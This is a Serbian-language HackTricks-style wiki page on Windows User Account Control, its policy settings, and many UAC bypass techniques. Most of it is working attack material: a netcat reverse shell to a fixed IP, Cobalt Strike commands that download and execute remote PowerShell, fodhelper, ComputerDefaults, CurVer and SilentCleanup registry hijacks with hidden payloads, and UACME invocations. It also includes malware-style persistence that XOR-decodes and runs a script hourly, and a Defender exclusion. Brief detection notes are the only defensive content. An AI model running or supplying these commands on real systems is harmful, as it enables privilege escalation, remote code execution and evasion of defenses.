# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Контрола корисничког налога

{{#include ../../banners/hacktricks-training.md}}

## UAC

[Контрола корисничког налога (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) је функција која омогућава **упит за потврду радњи са повишеним привилегијама**. Апликације имају различите нивое `integrity`, а програм са **високим нивоом** може да обавља задатке који **могу потенцијално да угрозе систем**. Када је UAC омогућен, апликације и задаци се увек **извршавају у безбедносном контексту налога који није администраторски** , осим ако администратор изричито не одобри тим апликацијама/задацима приступ систему на нивоу администратора ради извршавања. То је функција погодности која штити администраторе од ненамерних промена, али се не сматра безбедносном границом.<sup>[[2]](#references)</sup>

За више информација о нивоима интегритета:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

Када је UAC активан, корисник администратор добија два токена: стандардни кориснички токен за уобичајене радње на средњем нивоу интегритета и токен са администраторским привилегијама.

Ова [страница](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) детаљно описује рад UAC-а и обухвата процес пријављивања, корисничко искуство, као и архитектуру UAC-а.<sup>[[2]](#references)</sup> Администратори могу да користе безбедносне смернице за конфигурисање рада UAC-а у складу са потребама своје организације на локалном нивоу (помоћу програма secpol.msc), или да их конфигуришу и дистрибуирају путем објеката смерница групе (GPO) у окружењу домена Active Directory. Различита подешавања су детаљно описана [овде](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings). За UAC се може подесити 10 поставки смерница групе. Следећа табела садржи додатне детаље:

| Поставка смерница групе                                                                                                                                                                                                                                                                                                                                                           | Кључ регистратора                | Подразумевана поставка                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [Контрола корисничког налога: Режим одобравања администратора за уграђени администраторски налог](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (Онемогућено)                                             |
| [Контрола корисничког налога: Понашање упита за повишење привилегија за администраторе у режиму одобравања администратора](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (Тражи сагласност за бинарне датотеке које нису из оперативног система Windows на безбедној радној површини) |
| [Контрола корисничког налога: Понашање упита за повишење привилегија за стандардне кориснике](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (Тражи акредитиве на безбедној радној површини)         |
| [Контрола корисничког налога: Откривање инсталација апликација и упит за повишење привилегија](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (Омогућено; подразумевано онемогућено у издању Enterprise)           |
| [Контрола корисничког налога: Повисуј привилегије само извршним датотекама које су потписане и проверене](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (Онемогућено)                                             |
| [Контрола корисничког налога: Повисуј привилегије само апликацијама UIAccess које су инсталиране на безбедним локацијама](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (Омогућено)                                              |
| [Контрола корисничког налога: Покрени све администраторе у режиму одобравања администратора](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (Омогућено)                                              |
| [Контрола корисничког налога: Дозволи апликацијама UIAccess да затраже повишене привилегије без коришћења безбедне радне површине](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (Онемогућено)                                             |
| [Контрола корисничког налога: Пређи на безбедну радну површину приликом захтева за повишене привилегије](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (Омогућено)                                              |
| [Контрола корисничког налога: Виртуелизуј неуспела уписивања у датотеке и регистар на локације појединачних корисника](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (Омогућено)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Смернице за инсталирање софтвера у оперативном систему Windows

**Локалне безбедносне смернице** ("secpol.msc" на већини система) подразумевано су подешене тако да **спрече кориснике који нису администратори да инсталирају софтвер**. То значи да чак и ако корисник који није администратор може да преузме инсталациони програм вашег софтвера, неће моћи да га покрене без администраторског налога.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>Кључеви регистратора за принудно тражење повишених привилегија у UAC-у

Као стандардни корисник без администраторских права, можете обезбедити да UAC од стандардног налога **затражи акредитиве** када покуша да обави одређене радње. За ову радњу потребно је изменити одређене **кључеве регистратора**, за шта су вам потребне администраторске дозволе, осим ако не постоји **заобилажење UAC-а** или ако је нападач већ пријављен као администратор.

Чак и ако је корисник у групи **Администратори** , ове измене приморавају корисника да **поново унесе акредитиве налога** да би обављао административне радње.

**У пракси је ово корисно само ако већ имате токен са повишеним привилегијама, заобилажење UAC-а или погрешну конфигурацију која вам омогућава да измените ове кључеве; у супротном, упис у регистар је блокиран.**

Кључеви и уноси регистратора које морате да измените су следећи (са подразумеваним вредностима у заградама):

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

Ово се може урадити и ручно помоћу алатке „Локалне безбедносне смернице“. Након измене, за административне операције од корисника се тражи да поново унесе своје акредитиве.

### <span class="translation-source-anchor" id="note"></span>Напомена

**Контрола корисничког налога није безбедносна граница.** Стога стандардни корисници не могу да изађу из својих налога и стекну администраторска права без експлоата који омогућава локално повећање привилегија.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>Затражите од корисника „потпун приступ рачунару“

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>Privilegije UAC-a

- Zaštićeni režim Internet Explorera koristi provere integriteta kako bi sprečio procese visokog nivoa integriteta (kao što su veb-pregledači) da pristupaju podacima niskog nivoa integriteta (kao što je fascikla privremenih internet datoteka). To se postiže pokretanjem pregledača sa tokenom niskog nivoa integriteta. Kada pregledač pokuša da pristupi podacima sačuvanim u zoni niskog nivoa integriteta, operativni sistem proverava nivo integriteta procesa i u skladu s tim odobrava pristup. Ova funkcija pomaže u sprečavanju napada udaljenim izvršavanjem koda da pristupe osetljivim podacima na sistemu.
- Kada se korisnik prijavi u Windows, sistem kreira token za pristup koji sadrži listu privilegija korisnika. Privilegije su definisane kao kombinacija korisničkih prava i mogućnosti. Token sadrži i listu korisničkih akreditiva, koji se koriste za autentifikaciju korisnika na računaru i za pristup resursima na mreži.

### <span class="translation-source-anchor" id="autoadminlogon"></span>Automatska prijava administratora

Da biste konfigurisali Windows tako da se određeni korisnik automatski prijavljuje pri pokretanju sistema, podesite **registracioni ključ `AutoAdminLogon`**. Ovo je korisno za kioske ili potrebe testiranja. Koristite ovu mogućnost samo na bezbednim sistemima jer lozinku izlaže u registru.

Podesite sledeće ključeve pomoću uređivača registra ili komande `reg add`:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = korisničko ime
  - `DefaultPassword` = lozinka

Da biste se vratili na uobičajeni način prijavljivanja, podesite `AutoAdminLogon` na 0.

## <span class="translation-source-anchor" id="uac-bypass"></span>Zaobilaženje UAC-a

> [!TIP]
> Imajte na umu da je zaobilaženje UAC-a jednostavno ako imate grafički pristup žrtvinom računaru, jer možete samo da kliknete na „Yes“ kada se pojavi UAC upit.

Zaobilaženje UAC-a je potrebno u sledećoj situaciji: **UAC je aktiviran, vaš proces se izvršava u kontekstu srednjeg nivoa integriteta, a vaš korisnik pripada grupi administratora**.

Važno je napomenuti da je **mnogo teže zaobići UAC kada je podešen na najviši nivo bezbednosti (Always) nego na bilo koji drugi nivo (Default).**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>Brza početna procena iz ljuske srednjeg nivoa integriteta

Pre nego što pokušate da zaobiđete zaštitu, potvrdite da ste u odgovarajućoj situaciji i uporedite verziju sistema domaćina sa poznatim funkcionalnim metodama:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Praktične napomene:
- Ako je `EnableLUA=0`, zaobilaženje nije potrebno: svaki administratorski token može direktno da zatraži visok nivo integriteta.
- `ConsentPromptBehaviorAdmin=2` ili `5` uobičajen je scenario za metode automatskog podizanja privilegija ili zaobilaženja zasnovane na COM-u.
- `Always Notify` postavlja viši prag, ali ipak treba testirati konkretnu verziju umesto da pretpostavite da metod neće uspeti: UACME i dalje prati neke metode `AlwaysNotify compatible` na novijim verzijama Windowsa.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC је онемогућен

Ако је UAC већ онемогућен (`ConsentPromptBehaviorAdmin` је **`0`**), можете **покренути обрнуту љуску са администраторским привилегијама** (висок ниво интегритета) помоћу нечег попут:

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>Заобилажење UAC-а дуплирањем токена

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>Локални RPC + поново употребљиви објекат за отклањање грешака

Локални RPC интерфејс AppInfo `201ef99a-7fa0-444c-9399-19ba84f12a1a` може да креира процес са омогућеним отклањањем грешака. Процеси креирани ради отклањања грешака на истој нити деле њен објекат за отклањање грешака; догађај отклањања грешке при креирању садржи ручицу процеса са пуним приступом, чак и када резултат RPC позива сам по себи одобрава само ограничен приступ. То претвара поновну употребу објекта за отклањање грешака у механизам за заобилажење UAC-а за члана групе Administrators са средњим нивоом интегритета.<sup>[[11]](#references)[[12]](#references)</sup>

Практичан низ корака је:<sup>[[11]](#references)[[12]](#references)</sup>

1. Позовите локални RPC метод (директно или преко `NdrAsyncClientCall`) да бисте креирали жртвени процес који није повишен, са омогућеним отклањањем грешака.
2. Упитајте `ProcessDebugObjectHandle` помоћу `NtQueryInformationProcess`, одвојте га помоћу `NtRemoveProcessDebug`, задржите објекат и прекините жртвени процес.
3. Користите исти RPC интерфејс да креирате поуздани процес који се аутоматски повишава, а затим повежите сачувани објекат са позивајућом нити помоћу `DbgUiSetThreadDebugObject`.
4. Позовите `WaitForDebugEvent` и преузмите ручицу процеса из догађаја `CREATE_PROCESS_DEBUG_EVENT`; дуплирајте је помоћу `NtDuplicateObject` пре него што наставите.
5. Проследите дуплирану ручицу функцији `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` и покрените корисни терет помоћу проширене структуре почетних информација. Тиме се поново користи контекст повишеног процеса, а подређеном процесу се додељује веза са родитељем која изгледа поуздано.

Тражите кратак низ догађаја, а не само бинарну датотеку која се аутоматски повишава: креирање процеса преко локалног RPC-а AppInfo, упити за `ProcessDebugObjectHandle`, одвајање и поновно повезивање отклањача грешака, непосредан догађај отклањања грешке при креирању, дуплирање ручице, и подређени процес чији забележени родитељ не одговара процесу који је обавио API позиве за креирање.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>**Веома** основно „заобилажење“ UAC-а (пун приступ систему датотека)

Ако имате љуску корисника који је члан групе Administrators, можете **монтирати дељени ресурс C$** преко SMB-а (систем датотека) локално као нови диск и имаћете **приступ свему у систему датотека** (чак и почетној фасцикли администратора).

> [!WARNING]
> **Изгледа да овај трик више не функционише**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Заобилажење UAC-а помоћу Cobalt Strike-а

Технике за Cobalt Strike функционишу само ако UAC није подешен на највиши безбедносни ниво

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** и **Metasploit** такође имају неколико модула за **заобилажење** **UAC-а**.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>Повишени COM интерфејси (`ICMLuaUtil` / `CMSTPLUA`)

COM објекти који се аутоматски повишавају и даље представљају практичну површину за напад на UAC у савременим верзијама. UACME и даље бележи `ICMLuaUtil` као функционалан у актуелним гранама Windows-а, а алати за офанзивну безбедност настављају да прилагођавају `CMSTPLUA` комбиновањем интерактивног процеса радне површине, 64-битног извршавања и понекад маскирања PEB-а/процеса пре позивања COM Elevation Moniker-а.<sup>[[3]](#references)</sup>

Praktični saveti:
- Prednost dajte **64-bitnom** procesu u korisnikovoj **interaktivnoj sesiji** (obično `explorer.exe` ili njegovom podređenom procesu).
- Ako sirova ljuska ne radi, pokušajte ponovo pomoću BOF / UACME implementacije, umesto naivnog omotača oko `CreateProcess`.
- Očekujte da se podređeni proces pokrene kao **zaseban proces sa povišenim privilegijama**; mnogi BOF-ovi ne podižu privilegije trenutnog beacona unutar istog procesa.

### KRBUACBypass

Dokumentacija i alat na [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>Eksploatacije za zaobilaženje UAC-a

[**UACME**](https://github.com/hfiref0x/UACME) je zbirka tehnika za zaobilaženje UAC-a. Kompajlirajte ga pomoću Visual Studija ili MSBuild-a; tokom izgradnje nastaje nekoliko izvršnih datoteka (na primer, `Source\Akagi\output\x64\Debug\Akagi.exe`), pa izaberite metod koji odgovara verziji sistema na meti.<sup>[[3]](#references)</sup>\
Budite oprezni: neki načini zaobilaženja pokreću vidljive programe ili upite koji mogu upozoriti korisnika.<sup>[[3]](#references)</sup>

UACME navodi **verziju međuverzije od koje je svaka tehnika počela da funkcioniše**.<sup>[[3]](#references)</sup> Možete potražiti tehniku koja utiče na vaše verzije:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

Pomoću [ove](https://en.wikipedia.org/wiki/Windows_10_version_history) stranice možete dobiti izdanje Windowsa `1607` na osnovu verzija međuverzija.

Praktičan postupak je da prvo **utvrdite verziju međuverzije hosta**, pa tek onda primenite odgovarajući metod:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage` brzo upoređuje lokalnu međuverziju sa poznatim UAC metodama, što je korisno za brzo odbacivanje neupotrebljivih PoC-ova.<sup>[[4]](#references)</sup>
- `UACME` je i dalje najbolji javno dostupan katalog za povezivanje načina zaobilaženja sa tačnom međuverzijom. U verziji 3.7.1 dodati su metodi 83–85, dok su u prethodnom izdanju postojeći metodi ponovo testirani na sistemu **Windows 11 25H2**; ponovo proverite tabelu metoda i napomene o izdanju, umesto da pretpostavite da stari PoC i dalje radi bez izmena.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>WNF/UIAccess lanci koji funkcionišu i kada je uključeno „Always Notify“ (UACME 3.7.1)

Opcija `Always Notify` ne uklanja sve načine zaobilaženja UAC-a. UACME 3.7.1 implementira tri nova x64 metoda koji kombinuju stanje okruženja/protokola pod kontrolom korisnika sa ponašanjem povišenog zakazanog zadatka ili UIAccess-a, i označava ih kao kompatibilne sa `AlwaysNotify compatible`:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** preusmerite `SystemRoot` tako da proces koji pokreće WNF`\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` navede povišeni `taskhostw.exe` da učita `unifiedconsent.dll` sa druge lokacije. UACME prati ovaj metod od međuverzije 19041 sistema Windows 10.
- **84 — TabTip:** primenite isti primitiv promenljive okruženja na UIAccess `TabTip.exe`, koji učitava `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` ili `rsaenh.dll`, u zavisnosti od međuverzije, a zatim pređite u kontekst UIAccess-a visokog integriteta koji se time dobija. UACME prati ovaj metod od sistema Windows 8.1 / Server 2016.
- **85 — Narrator:** otmite protokol `feedback-hub` za pojedinačnog korisnika, upravljajte Naratorom pomoću `Alt+CapsLock+F`, a zatim pokrenite upisivu kopiju programa `osk.exe` koja učitava `OskSupport.dll` sa druge lokacije. Potrebna je interaktivna radna površina; metod se prati od sistema Windows 10 1809 / Server 2019.

Nakon što izgradite jedinice korisnog opterećenja i Akagi, prema dokumentaciji za UACME, pozovite odgovarajući broj metoda (opciona komanda je podrazumevano `cmd.exe`):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

Metodi 84 i 85 zavise od UIAccess-a/interakcije sa radnom površinom, zato nemojte očekivati da će raditi neizmenjeni iz sesije 0 ili neinteraktivne servisne ljuske. Sva tri menjaju stanje okruženja/protokola i postavljaju DLL-ove; pregledajte implementaciju i nakon testiranja uklonite te artefakte.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Zaobilaženje WebView2 učitavača u Quick Assist-u (Uvek obaveštavaj)

Na klasičnom UAC-u, potpisani UIAccess `QuickAssist.exe` može da se pokrene bez upita za potvrdu čak i kada je podešeno **Uvek obaveštavaj**. Njegov WebView2 učitavač prihvata `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder` zaobilaženje podešeno za korisnika, sa vrednošću niske `QuickAssist.exe` koja pokazuje na izabranu fasciklu. Ako ta fascikla sadrži napadačev DLL na lokaciji `EBWebView\x64\EmbeddedBrowserWebView.dll` (ili `x86` za 32-bitnu verziju), DLL se učitava unutar UIAccess procesa visokog integriteta. Ovo **još nije administratorski token**: da biste stekli administratorske privilegije, pređite u postojeći proces visokog integriteta sa prozorom na istoj radnoj površini ili pokrenite dostupni zadatak sa povišenim privilegijama koji će ga kreirati, koristeći [postupak UIAccess sa kukom za prozor/ručkom procesa](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape).<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Izvorni PoC pakuje WebView2 DLL i resurs verzije, zapisuje privremeno zaobilaženje, pokreće `ms-quick-assist:` i nakon toga uklanja svoje artefakte. Napravite PoC i njegovu DLL datoteku za primer, a zatim ga testirajte iz interaktivne klijentske sesije sa instaliranim Quick Assist-om i WebView2-om; metod **81** u UACME-u je još jedna implementacija. Nemojte pretpostavljati da ovo funkcioniše u aktuelnim verzijama **Administrator Protection** : Microsoft je promenio pokretanje UIAccess-a tako da koristi filtrirani token administratorskog naloga u senci, čime se uklanja preduslov za zajednički korisnički profil kod ovog zaobilaženja učitavača.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>Заобилажење UAC-а – fodhelper.exe (отмица регистра)

Поуздани бинарни фајл `fodhelper.exe` се аутоматски покреће са повишеним привилегијама у новијим верзијама Windows-а. При покретању, он упитује путању регистра у наставку, специфичну за корисника, а да не проверава глагол `DelegateExecute`. Постављање команде на то место омогућава процесу средњег нивоа интегритета (корисник је члан групе Administrators) да покрене процес високог нивоа интегритета без UAC упита.

Путања регистра коју упитује fodhelper:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>PowerShell кораци (поставите корисни терет, па покрените)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- Функционише када је тренутни корисник члан групе Administrators, а ниво UAC-а је подразумеван/попустљив (не „Always Notify“ са додатним ограничењима).
- Користите путању `sysnative` да бисте из 32-битног процеса покренули 64-битни PowerShell на 64-битном Windows-у.
- Корисни терет може бити било која команда (PowerShell, cmd или путања до EXE фајла). Ради прикривености избегавајте корисничке интерфејсе који приказују упите.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>Окидач `ComputerDefaults.exe` за исти руковалац `ms-settings`

`ComputerDefaults.exe` разрешава исту корисничку асоцијацију `ms-settings\Shell\Open\command` као и `fodhelper.exe`.<sup>[[13]](#references)[[14]](#references)</sup> Након постављања подразумеване команде и празне вредности `DelegateExecute` изнад, користите `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` као алтернативни окидач; не понављајте подешавање регистра.<sup>[[13]](#references)[[14]](#references)</sup> И даље важе предуслови за администратора средњег нивоа интегритета и смернице UAC-а наведени изнад у напоменама за `fodhelper.exe`.<sup>[[2]](#references)[[3]](#references)</sup> UACME бележи овај окидач од Windows 10 RS4 (верзија 17134), па проверите да ли ради на циљној верзији.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>Варијанта отмице CurVer/екстензије (само HKCU)

Недавни примери злоупотребе `fodhelper.exe` избегавају `DelegateExecute` и уместо тога **преусмеравају ProgID за `ms-settings`** преко корисничке вредности `CurVer`. Бинарни фајл који се аутоматски покреће са повишеним привилегијама и даље разрешава руковалац у оквиру `HKCU`, па за постављање кључева није потребан администраторски токен:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

Када добије повишене привилегије, злонамерни софтвер често **онемогућава будуће упите** постављањем `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` на `0`, а затим спроводи додатне мере заобилажења одбране (нпр. `Add-MpPreference -ExclusionPath C:\ProgramData`) и поново успоставља перзистентност како би се покретао са високим нивоом интегритета. Типичан задатак перзистентности чува **XOR-шифровану PowerShell скрипту** на диску и сваког сата је декодира и извршава у меморији:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

Ова варијанта и даље уклања дропер и оставља само припремљене корисне терете, па откривање зависи од надгледања **отмице `CurVer`**, измене вредности `ConsentPromptBehaviorAdmin`, додавања изузетка у Defender или заказаних задатака који у меморији дешифрују PowerShell.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>Заобилажење UAC-а преко задатка `SilentCleanup` (`HKCU\Environment\windir`)

`SilentCleanup` покреће `cleanmgr.exe` са највишим привилегијама и проширује `%windir%` из корисничког окружења. Ако контролишете `HKCU\Environment\windir`, можете да преусмерите то проширивање на произвољну команду и добијете висок ниво интегритета без дијалога за сагласност.<sup>[[8]](#references)</sup> Ову методу и даље вреди тестирати на новијим верзијама, јер UACME и даље наводи ову технику као активну, а праћење недавних проблема показује да у Windows 11 24H2 могу бити потребна само мања прилагођавања наводника.<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

Ако задатак на тој верзији ставља путању под наводнике, покушајте поново са корисним теретом који се завршава наводником (на пример `cmd.exe"`). Увек уклоните `HKCU\Environment\windir` након тестирања.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>Још начина за заобилажење UAC-а

Многи класични начини заобилажења UAC-а који злоупотребљавају токове корисничког интерфејса, COM објекте или интеракцију са радном површином захтевају **потпуно интерактивну сесију** са жртвом; уобичајена `nc.exe` љуска или сервис који ради у **сесији 0** често нису довољни.

То често можете решити помоћу **meterpreter** сесије. Пређите на **процес** чија је вредност **Session** једнака **1**:

![Подесите ms-settings да користи прилагођену екстензију (.thm) и повежите ту екстензију са нашим корисним програмом — Још начина заобилажења UAC-а: то можете урадити помоћу meterpreter сесије. Пређите на процес чија је вредност Session...](<../../images/image (863).png>)

(_explorer.exe_ би требало да ради)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>Заобилажење UAC-а помоћу GUI-ја

Ако имате приступ **GUI-ју, можете једноставно да прихватите UAC упит** када се појави; заправо вам није потребно техничко заобилажење. Зато је добијање GUI сесије често довољно да се заобиђу практичне препреке које намеће UAC.

